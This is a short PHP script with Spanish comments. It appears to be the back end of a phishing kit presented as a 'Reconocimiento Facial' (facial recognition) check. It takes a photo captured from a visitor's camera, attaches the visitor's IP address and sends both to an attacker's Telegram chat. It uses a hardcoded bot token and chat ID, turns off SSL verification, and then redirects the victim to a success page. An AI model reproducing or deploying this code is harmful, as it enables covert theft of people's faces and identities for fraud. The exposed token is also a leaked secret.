<?php
// Configuración del Bot de Telegram
define('BOT_TOKEN', '7945542556:AAGAeGTHrE0i0YTCWqL4FxlwyWT_urry51M');
define('CHAT_ID', '5452961674');  // Reemplaza con tu chat ID

// Verificar que sea una petición POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: face.html');
    exit();
}

// Obtener la imagen en base64
$photoBase64 = $_POST['photo_data'] ?? '';

if (empty($photoBase64)) {
    die('No se recibió ninguna foto');
}

// Remover el prefijo "data:image/jpeg;base64," o "data:image/png;base64,"
$imageData = preg_replace('/^data:image\/\w+;base64,/', '', $photoBase64);

// Decodificar base64 a binario
$imageBinary = base64_decode($imageData);

if ($imageBinary === false) {
    die('Error al decodificar la imagen');
}

// Crear un nombre único para el archivo
$fileName = 'facial_' . time() . '_' . uniqid() . '.jpg';
$tempFile = sys_get_temp_dir() . '/' . $fileName;

// Guardar temporalmente la imagen
file_put_contents($tempFile, $imageBinary);

// Preparar el mensaje de texto
$caption = "*Reconocimiento Facial*\n\n";
$caption .= "*IP:* " . $_SERVER['REMOTE_ADDR'] . "\n";
$caption .= "━━━━━━━━━━━━━━━\n";
$caption .= "@Brknshinexxx";

// Enviar foto a Telegram
$url = "https://api.telegram.org/bot" . BOT_TOKEN . "/sendPhoto";

$postData = [
    'chat_id' => CHAT_ID,
    'caption' => $caption,
    'parse_mode' => 'Markdown',
    'photo' => new CURLFile(realpath($tempFile))
];

$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);

$result = curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

// Eliminar el archivo temporal
unlink($tempFile);

// Verificar si se envió correctamente
$responseData = json_decode($result, true);

if ($httpCode == 200 && isset($responseData['ok']) && $responseData['ok'] === true) {
    // Éxito - redirigir a página de confirmación
    header('Location: success.html');
    exit();
} else {
    // Error
    echo "Error al enviar la foto. Código HTTP: " . $httpCode;
    echo "<br>Respuesta: " . htmlspecialchars($result);
}
?>
